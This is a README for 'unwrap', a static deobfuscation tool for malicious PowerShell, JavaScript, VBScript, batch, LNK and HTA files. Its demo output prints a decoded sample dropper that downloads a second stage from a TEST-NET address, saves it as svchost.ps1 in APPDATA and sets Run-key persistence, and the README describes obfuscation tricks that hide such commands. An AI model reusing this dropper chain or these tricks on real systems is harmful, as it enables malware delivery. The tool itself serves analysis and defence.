# unwrap

**Peel the obfuscation off malicious PowerShell, JavaScript, VBScript and batch, layer by layer, without ever running them.** It opens the files they arrive in, too: Windows shortcuts (`.lnk`) and HTML applications (`.hta`, `.html`). Base64, gzip, XOR, `-EncodedCommand`, format strings, char codes, reversing, junk-replace, packers and Invoke-Obfuscation's tricks all come off, statically, and every layer stays on screen. Then it pulls out the IOCs and maps what the script does to MITRE ATT&CK. Pure Python standard library, zero dependencies.

[![ci](https://github.com/njuj/unwrap/actions/workflows/ci.yml/badge.svg)](https://github.com/njuj/unwrap/actions/workflows/ci.yml)
![python](https://img.shields.io/badge/python-3.10%2B-00ff9c?labelColor=0b0f17)
![deps](https://img.shields.io/badge/dependencies-0-00ff9c?labelColor=0b0f17)
![verified](https://img.shields.io/badge/verified_against-PowerShell_·_Node_·_cscript_·_cmd-00ff9c?labelColor=0b0f17)
![license](https://img.shields.io/badge/license-MIT-00ff9c?labelColor=0b0f17)

<p align="center"><img src="docs/banner.svg" width="100%" alt="unwrap: how it works"/></p>

<p align="center"><img src="docs/demo.svg" width="100%" alt="unwrap running in a terminal"/></p>

```text
$ python examples/make_samples.py --lnk | unwrap -
 unwrap v0.3.0  ·  stdin  ·  7 layer(s)  ·  31 rewrite(s)  ·  0.01s

 CONTAINER  lnk
   target       C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe
   arguments    3,848 chars
   working dir  %TEMP%
   icon         %ProgramFiles(x86)%\Microsoft\Edge\Application\msedge.exe
   window       minimized, not activated
   built on     desktop-7rq2k1

 LAYER 0  powershell  ·  3,906 chars
   C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -nop -w hidden -enc JgAoACAAJABzAEgAZQBsAEwASQBkAFsAMQBdACsAJABzAGgARQBsAEwAaQBEAFsAMQAzAF0AKwAnAHg...
   └ decoded: encoded-command  ·  -EncodedCommand: Base64 of UTF-16LE (3,568 chars)

 LAYER 1  powershell  ·  1,301 chars  ·  rewrites: automatic-variable ×2, index ×2, concatenation ×2, parentheses ×2, invoke-alias ×1
   iex '.( $pShoMe[21]+$psHomE[30]+''X'') (-join ([Convert]::FromBase64String(''MhUNFBAeVj4DGwsJHhsIGwgbEhsUFVtTUzUeDFY0GREeGA9bMjRVKA8JHhoWKR4aHx4JU1M1HgxWNBkR...
   └ decoded: invoke-expression  ·  Invoke-Expression of a literal

 LAYER 2  powershell  ·  1,263 chars  ·  rewrites: automatic-variable ×2, index ×2, concatenation ×1, parentheses ×1, invoke-alias ×1
   ieX (-join ([Convert]::FromBase64String('MhUNFBAeVj4DGwsJHhsIGwgbEhsUFVtTUzUeDFY0GREeGA9bMjRVKA8JHhoWKR4aHx4JU1M1HgxWNBkRHhgPWzI0VTgUFgsJHggIEhQVVT8eHRcaDx4o...
   └ decoded: xor  ·  Base64 -> XOR with 0x7b

 LAYER 3  powershell  ·  884 chars  ·  rewrites: backtick ×5
   Invoke-Expression ((New-Object IO.StreamReader((New-Object IO.Compression.DeflateStream([IO.MemoryStream][Convert]::FromBase64String('XVRLblsxDLxKVo0NsIAoUb8...
   └ decoded: deflate-base64  ·  Base64 -> raw deflate (497 -> 1,190 bytes)

 LAYER 4  powershell  ·  320 chars  ·  rewrites: char-array ×1, parentheses ×2, invoke-alias ×1
   IEX '&(''IEX'') ((''{1}{0}'' -f ''CU:\Software\Microsoft\Windows\CurrentVersion\Run'''' -Name Updater -Value "powershell -w hidden -f $d"'',''$u = ''''http:/...
   └ decoded: invoke-expression  ·  Invoke-Expression of a literal

 LAYER 5  powershell  ·  274 chars  ·  rewrites: format-operator ×1, parentheses ×2, invoke-alias ×1
   IEX '$u = ''http://203.0.113.50/update/stage2.ps1'' $d = "$env:APPDATA\Microsoft\svchost.ps1" (New-Object Net.WebClient).DownloadFile($u, $d) New-ItemPropert...
   └ decoded: invoke-expression  ·  Invoke-Expression of a literal

 FINAL  powershell  ·  255 chars  ·  rewrites: constant-variable ×2
   $d = "$env:APPDATA\Microsoft\svchost.ps1"
   (New-Object Net.WebClient).DownloadFile('http://203.0.113.50/update/stage2.ps1', $d)
   New-ItemProperty -Path 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run' -Name Updater -Value "powershell -w hidden -f $d"

 INDICATORS
   urls      hxxp://203[.]0[.]113[.]50/update/stage2.ps1
   ips       203[.]0[.]113[.]50
   paths     C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe
   paths     $env:APPDATA\Microsoft\svchost.ps1
   registry  HKCU:\Software\Microsoft\Windows\CurrentVersion\Run

 BEHAVIOUR
   T1027      pads its arguments so the shortcut's Properties dialog shows only blanks  → 260 leading blank characters before '-nop -w hidden -enc JgAoACAAJABzAEgAZQBs'
   T1204.002  is a shortcut that starts powershell.exe  → C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe
   T1036      borrows another program's icon to look like a document or folder  → %ProgramFiles(x86)%\Microsoft\Edge\Application\msedge.exe
   T1564.003  starts minimized without taking focus  → ShowCommand = 7
   T1105      downloads content from the network  → (New-Object Net.WebClient).DownloadFile('http://203.0.113.50/update/stage2.ps1', $d)
   T1059      executes code it built at run time  → IEX '$u = ''http://203.0.113.50/update/stage2.ps1''
   T1140      decodes data at run time  → ...flateStream([IO.MemoryStream][Convert]::FromBase64String('XVRLblsxDLxKVo0NsIAoUb8DdJEbB
   T1547.001  writes an autorun registry key  → ...'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run' -Name Updater -Value "powershell
   T1564.003  hides its window  → ...-Name Updater -Value "powershell -w hidden -f $d"
   keyword matches are weak evidence: legitimate scripts use the same commands

 stopped: nothing left to decode
```

An "invoice" shortcut, the way phishing delivers them now. It starts `powershell.exe`, wears Microsoft Edge's icon, opens minimized, and pushes its command 260 blanks to the right, past everything the shortcut's Properties dialog shows. unwrap reads the shortcut without opening it (the target, arguments, icon, window and the NetBIOS name of the machine it was built on), then peels the command. Inside: an IEX spelled out of `$PSHome[21]+$PSHome[30]+'x'`, Invoke-Obfuscation style, running an XOR'd blob, which inflates a deflate stream, which builds a `[char[]]` array, which is a shuffled `-f` format string. Seven layers later: the download URL, the drop path and the Run-key persistence, with the variable `$u` folded into the download call. `$d` stays a variable on purpose: `"$env:APPDATA\..."` is only known at run time, and unwrap never guesses.

`unwrap examples/samples/dropper.bat` peels the same chain from behind a batch launcher that hides `powershell` in `set` variables and carets. The sample is harmless and generated (`python examples/make_samples.py`, which also writes a JScript loader and a VBScript macro): its address is TEST-NET and nothing in it is meant to run.

## How it works

Each layer goes through two kinds of step, and neither one executes anything:

* **Rewrites** evaluate small expressions made only of literals and write the result back as a literal: `'Inv'+'oke'` becomes `'Invoke'`, `[char]73` becomes `'I'`, `("{1}{0}" -f 'b','a')` becomes `'ab'`. They run to a fixed point, so `('{0}{1}' -f ('a'+'b'), [char]99)` collapses completely.
* **Decoders** recognise a whole wrapper (`-EncodedCommand`, Base64 + gzip, `iex '...'`, `eval(...)`, `Execute ...`) and hand the hidden script on as the next layer. A wrapper that *runs* code also fixes the next layer's language. When `Execute()` peels a layer, that layer is VBScript, even if it mentions `powershell -nop` all over.

Two details carry most of the weight:

* **Literal awareness.** Nested layers live inside string literals of the outer layer. A rewrite that folded `[char]73` *inside* `'...[char]73...'` would corrupt the outer quoting, so every rewrite and decoder skips matches that start or end inside a literal. The literal patterns are unrolled loops that never open on the second half of an escape (`''`, `` `" ``, `\'`, `""`), so they stay linear on megabyte-sized hostile input.
* **Faithful semantics, checked against the real thing.** `-replace` is a case-insensitive regex, while `.Replace()` is a literal and case-sensitive. `$ShellId`, `$PSHome`, `$env:ComSpec`, `$env:Public` and `$VerbosePreference` are only substituted where they are indexed, because only those values are the same on every Windows machine. A variable is folded only when it is assigned once, and never into an expandable `"...$x..."` string. Its assignment is dropped only when nothing else (`${x}`, `$script:x`) still refers to it.

## Containers

| File | What unwrap reads | What it reports about the container |
|---|---|---|
| **`.lnk` shortcut** | the target (from LinkInfo, the shell item list or the environment block), the arguments, working directory, icon and window state, per MS-SHLLINK. Target and arguments become layer 0, in the target's language | arguments padded past the Properties dialog (T1027), a shortcut that starts an interpreter or LOLBin (T1204.002), a borrowed icon (T1036), a minimized window (T1564.003), and the NetBIOS name of the machine that built it, a pivot across a campaign |
| **`.hta` / `.html`** | every inline `<script>` block, by language (VBScript or JavaScript). The language with the most code becomes layer 0 | an HTML application, which `mshta.exe` runs with the user's full rights (T1218.005), and HTML smuggling, a file built in the browser and handed over as a download (T1027.006). The smuggled file comes out as a binary payload with its SHA-256 |

A shortcut is never resolved or opened, and nothing it points to is touched. Shortcuts shaped like the one above are what antivirus quarantines on sight, so the tests and the sample build them in memory and pipe them to `unwrap -`. One written to disk can be read as long as the scanner leaves it there.

## What it peels

| | Rewrites (folded in place) | Decoders (next layer) |
|---|---|---|
| **PowerShell** | backtick escapes (but not `` `n `` `` `t ``…), `[char]N`, `[char[]](…) -join`, `-join [char[]]`, `%{[char]$_}`, `[string]::Join`, `-f` format strings, `+` concatenation, `-join` lists, `[-1..-n]` reversal, `-replace` / `-creplace` / `.Replace()`, string indexing, constant variables, here-strings, `&('iex')` / `.("New-Object")`, Invoke-Obfuscation IEX spellings (`$ShellId[1]+$ShellId[13]+'x'`, `$env:ComSpec[4,15,25]-Join''`, `(gv '*mdr*').Name[3,11,2]-Join''`, …) | `-EncodedCommand` (every abbreviation), `[Text.Encoding]::X.GetString(FromBase64String)`, `GzipStream` / `DeflateStream`, `-bxor`, `iex` / `Invoke-Expression` / `\| iex`, `[ScriptBlock]::Create`, `$ExecutionContext.InvokeCommand`, `powershell -Command` |
| **JavaScript** | `String.fromCharCode`, `atob`, `unescape` / `decodeURI(Component)`, `\x` `\u` `\u{}` escapes, concatenation, `split('').reverse().join('')`, `replace` / `replaceAll` (string and regex) | `eval`, `Function(…)()`, `document.write`, Dean Edwards' `p,a,c,k,e,d` packer |
| **VBScript** | `Chr` / `ChrW` (`&H`), `vbCrLf` & co, `&` / `+` concatenation, `StrReverse`, `Replace` | `Execute`, `ExecuteGlobal`, `Eval` |
| **Batch** | `^` carets, `set` + `%var%` / `%var:~start,len%` expansion | (hands `powershell -enc` to the PowerShell decoders) |
| **Any** | | long Base64 or hex literals. Text becomes the next layer; a PE, ELF, ZIP, PDF, gzip or OLE payload is reported as an artifact with its SHA-256 |

## Proof that it works

### 1. Round trip: obfuscate, unwrap, demand the exact original

[`tests/obfuscator.py`](tests/obfuscator.py) goes the other way. It wraps harmless payloads in 22 techniques (10 PowerShell, 8 JavaScript, 4 VBScript), plus a batch launcher. The payloads contain the characters that make quoting hard: both quotes, backticks, `$`, braces and line breaks. Because every technique maps code to code, they stack in any order, and unwrap has to hand back the payload **character for character**.

| Check | Cases | Exact payload back |
|---|---:|---:|
| every technique alone × every payload × 8 seeds | 864 | 864 |
| random stacks, 2 to 5 layers deep, three languages | 9,000 | **9,000** |
| batch launchers around PowerShell stacks | 40 | 40 |
| Invoke-Obfuscation launchers (`&$spelled (…)`, `(…) \| .$spelled`) | 400 | 400 |

### 2. Differential: the real interpreters agree with the obfuscator

A round trip alone could be a closed loop, where the obfuscator and unwrap agree with each other and both are wrong. So [`tests/test_interpreters.py`](tests/test_interpreters.py) hands the obfuscator's output to the real interpreters. Only the string-building half runs: the "execute it" wrapper (`iex`, `eval`, `Execute`, `call`) is swapped for a print, so the interpreter computes the hidden code and returns it as data. The payloads are never run.

| Interpreter | Expressions evaluated | Disagreements |
|---|---:|---:|
| Windows PowerShell 5.1 | 654 | **0** |
| Node.js | 384 | **0** |
| Windows Script Host (`cscript`) | 192 | **0** |
| `cmd.exe` (`set` / `%var%` / `^`) | 60 | **0** |
| Invoke-Obfuscation IEX spellings, on a real Windows machine | 14 distinct | **0** (all spell `iex`) |

In CI, the same tests run on Linux and macOS against PowerShell 7 (`pwsh`) and Node.js.

The differential run caught a bug in the harness itself (line breaks written twice). Real PowerShell also settled a semantic question: in 5.1, `` Writ`e-Output `` runs as `Write-Output`, while `` a`nb `` is a line break *even unquoted*. The backtick rule follows that behaviour, not a guess.

### 3. Hostile input

| Check | Result |
|---|---|
| fuzzing: 30,000 randomly mutated multi-layer samples | **0 crashes**, slowest 0.62 s |
| 5 MB random Base64 literal | 3.7 s |
| 1 MB of unbalanced quotes / an unterminated 1 MB string | 1.0 s / 0.7 s |
| 200,000-term `'a'+'a'+…` chain · 100,000 `[char]` · 100,000 `Chr()` | 1.1 s · 0.9 s · 0.6 s |
| a 100 KB variable used 2,000 times (200 MB if propagated) | 0.12 s: propagation is capped at 1 MB of growth |
| decompression bomb | refused above 50 MB inflated |
| layers · rewrite passes · input size | capped at 32 · 200 · 20 MB |

0.3.0 attacked the limits themselves, with synthetic probes measured on 0.2.0 and again after the fix
(`tests/test_hardening.py` holds a test for every fix, and each of those fails on 0.2.0):

| Probe (0.2.0) | 0.2.0 | 0.3.0 |
|---|---|---|
| `-replace '(a+)+$'` on 26 characters (the pattern comes from the script) | 16 s, doubling per character | not run: 0.01 s |
| `-replace 'a*a*a*b'` on 3,000 characters | over 60 s | not run: 0.02 s |
| 130 bytes of JavaScript `.replaceAll('x','xxxxxxxxxx')` x7 (10 M characters) | 2.2 GB of memory | 59 MB |
| packer whose 2,000 words each expand to 100 KB | 403 MB of memory | 22 MB: stops at the 20 MB layer limit, noted |
| a `set` variable expanding into itself, 11 deep | 42 M characters | 5 M characters: stops at the limit, noted |
| 300 variables of 1 KB, each used 1,000 times | over 60 s | 1.9 s, 108 MB: stops at the limit, noted |
| 40,000 unclosed here-strings · 100,000 unclosed `<script>` · 200 KB of `a.` (e-mail scan) · 100,000 `.run(` | each over 60 s | under 1 s |
| a number of 5,000 digits in `[-1..-N]`, `{N}`, `%v:~N%`, `-bxor N`, a packer radix | crash (`ValueError`) | left unfolded |
| a shortcut whose shell item list is cut short | "damaged shortcut", arguments lost | arguments read |
| `ESC[2J`, `ESC]0;title`, U+202E in a script or a shortcut field | printed raw to the terminal | printed as `\x1b[2J`, `\u202e` |

Fuzzing found one real crash: malformed JavaScript escapes (`\u{}`, `\9`, a lone `\x`) made the escape decoder raise. They now decode the way JavaScript decodes them. Timing found two more problems. An unterminated run of `''` escapes cost O(n²) (8,000 of them took 14.6 s, now 0.06 s), and a variable that would have grown to 200 MB made unwrap hang. Both are fixed and covered by tests.

## Usage

```bash
pip install git+https://github.com/njuj/unwrap

unwrap suspicious.ps1                       # a script
unwrap Invoice.pdf.lnk                      # a shortcut: its target and arguments, then the layers
unwrap update.hta                           # the scripts of an HTML application or a smuggling page
unwrap -c "powershell -nop -enc SQBFAFgA..."   # a command line from a log or an EDR alert
unwrap - < dropper.txt                      # stdin (UTF-8 or UTF-16)
unwrap loader.js --full                     # every layer in full, not a preview
unwrap macro.vbs --layers-dir layers/       # each layer written to layers/layer-NN.txt
unwrap dropper.bat --json | jq .final       # machine-readable, for pipelines
```

| Option | |
|---|---|
| `--full` | print every layer in full |
| `--layers-dir DIR` | write each layer to `DIR/layer-NN.txt` |
| `--json` | layers, decoders, artifacts, indicators and behaviours as JSON |
| `--no-defang` | print indicators live (they are defanged by default: `hxxp://203[.]0[.]113[.]50/…`) |
| `--max-layers N` | stop after N layers (default 32) |
| `--timeout SECONDS` | stop peeling after this long (default 60, `0` for no limit); the result is marked incomplete |
| `--no-color` | plain output (also when `NO_COLOR` is set or output is not a terminal) |

Exit codes: `0` done, `2` the input could not be read, a bad option, or an internal error (its traceback,
escaped, on stderr).

As a library:

```python
from unwrap import unwrap

result = unwrap(open("dropper.ps1", encoding="utf-8").read())
print(result.final)                       # the innermost layer
for layer in result.layers:               # every layer, with its language, rewrites and decoder
    print(layer.index, layer.language, layer.decoded_by and layer.decoded_by.technique)
```

### JSON

`--json` keeps every 0.2.0 field and only adds keys (`schema_version: 2`): `complete` (false when any limit
was hit), `limits_hit` (each limit, with its layer and rule), and per behaviour `basis` (`container
structure` or `keyword`), `strength` and `layer` (the layer its evidence was read from). The JSON is
ASCII-only, so every control or bidi character arrives escaped.

## How sure is it

* **The layers are exact.** Each one is the literal result of folding expressions made of literals, and
  the round-trip and differential tests above hold it to the real interpreters character for character.
  A fold unwrap cannot do exactly (an unknown value, a pattern it will not run) is left in place, never guessed.
* **Behaviours are evidence, not a verdict.** unwrap does not call a file malicious or clean. Each
  behaviour carries its evidence (the statement it was seen in), the layer, a `basis` and a `strength`:

  | Basis | Strength | Meaning |
  |---|---|---|
  | `keyword` | `weak` | a command or API name in the script (`iex`, `DownloadFile`, `VirtualAlloc`…): legitimate scripts use them too |
  | `container structure` | `suspicious` | a trick read from the file itself: arguments padded past the Properties dialog (T1027), a borrowed icon (T1036), HTML smuggling (T1027.006) |
  | `container structure` | `informational` | a fact about the file: a shortcut that starts an interpreter, a minimized window, an HTML application |

  MITRE ATT&CK ids name the technique the evidence points at; a keyword alone does not prove it was used.
* **Incomplete is said out loud.** A limit that is hit (time, layer size, layer count, rewrite passes) is
  printed as `limit: …` and `the analysis above is incomplete`, and listed in the JSON `limits_hit`.

## Limits, plainly

* unwrap evaluates expressions built from **literals**. Values that come from the environment, files, the network or user input are unknown, apart from the few automatic variables that are the same on every Windows machine. It shows such code as it is and does not guess.
* It works on patterns and a literal-aware tokenizer, not a full parser for four languages. Exotic syntax can leave a layer partly folded. That layer is still printed, so nothing is hidden.
* It does not try to recover keyed encryption (AES, RC4, custom loops). A binary payload is reported with its SHA-256 so you can pivot on it.
* Constant propagation is deliberately conservative: one assignment, at most 1 MB of growth.
* In an HTML file with both VBScript and JavaScript, the language with more code is unwrapped; the other is counted, not peeled. A shortcut's target is read from the shell item list only when LinkInfo is missing, and that reading is best effort.

### Known limits of the limits

* `--timeout` is checked between rewrite rules and between decoders. One rule's pass over one layer is not
  interrupted, so a run ends after the step in progress. The library's `unwrap()` has no time limit unless
  `timeout=` is given: 200 nested parentheses before 3 MB of text still take over two minutes there.
* Memory is bounded per layer, not across layers: 32 layers of 15 MB each (a chain of compressed stages)
  took 95 s and 480 MB.
* Regular expressions from the script (`-replace`, `.replace(/…/)`) are only folded when Python runs them
  in linear time: no backreferences, lookarounds, quantified groups or alternation inside a group, and an
  open quantifier (`*`, `+`, `?`, `{n,}`) only at the end of an alternative. Pattern length × subject length
  is capped at 2·10⁹, each repeat count weighed as that many characters. Anything else stays unfolded and
  visible, so a layer may be only partly folded.
* A here-string body stops at the next opener of its own kind: a `@'…'@` whose body holds a line ending
  in `@'` is not read as one literal (PowerShell would end it at the inner terminator anyway).
* An e-mail address is found with a local part of at most 64 characters (the RFC limit).
* The language of a layer is guessed from its first 200 KB.

## Safety and limits

unwrap never executes, imports or evaluates the input, and it never touches the network. Indicators are defanged unless you ask otherwise.

| Limit | Value |
|---|---|
| bytes read from a file or stdin | 80 MB (a bigger file, a device or an endless pipe is refused, not read whole) |
| one layer, also while folding | 20 MB: a fold that would build more is not made, earlier folds are kept |
| inflated gzip / deflate | 50 MB |
| layers · rewrite passes | 32 · 200 |
| time | `--timeout`, 60 s |
| regex folds | linear patterns only, (pattern + repeat counts) × subject ≤ 2·10⁹ |

Text read from the input (script lines, shortcut fields, file names, evidence, indicators) is printed with
control characters, line separators, bidi overrides and invisible format characters escaped (`\x1b`,
`\u202e`), so a script cannot move the cursor, hide or reverse a line or rename the terminal. A literal
backslash sequence in the script looks the same as an escaped one; the JSON output is exact. Escaping goes by
Unicode category: every control, format (bidi, zero-width, tag characters), line or paragraph separator, lone
surrogate and code point unassigned in the running Python's Unicode; private-use characters are not escaped.
`--layers-dir` writes each layer as text to `layer-NN.txt` and nothing else: a binary payload is only
reported with its SHA-256 and never written, so no peeled payload lands on disk as something that runs. The test suite runs real interpreters only on string-building expressions with harmless payloads. Dropper-shaped samples are generated on demand rather than committed.

Antivirus can still flag this repository or what its tests write. `tests/obfuscator.py` holds pieces of the launch
lines that droppers use, and Microsoft Defender's machine-learning detections have quarantined one version of it
(commit `2f301bd`, as `Wacatac.H!ml` and `Sabsik.EN.A!ml`) and the VBScript cases the tests generate. Microsoft has not
reviewed those detections. If your antivirus removes the file, the tests that import it fail; unwrap itself does not
use it.

## License

MIT
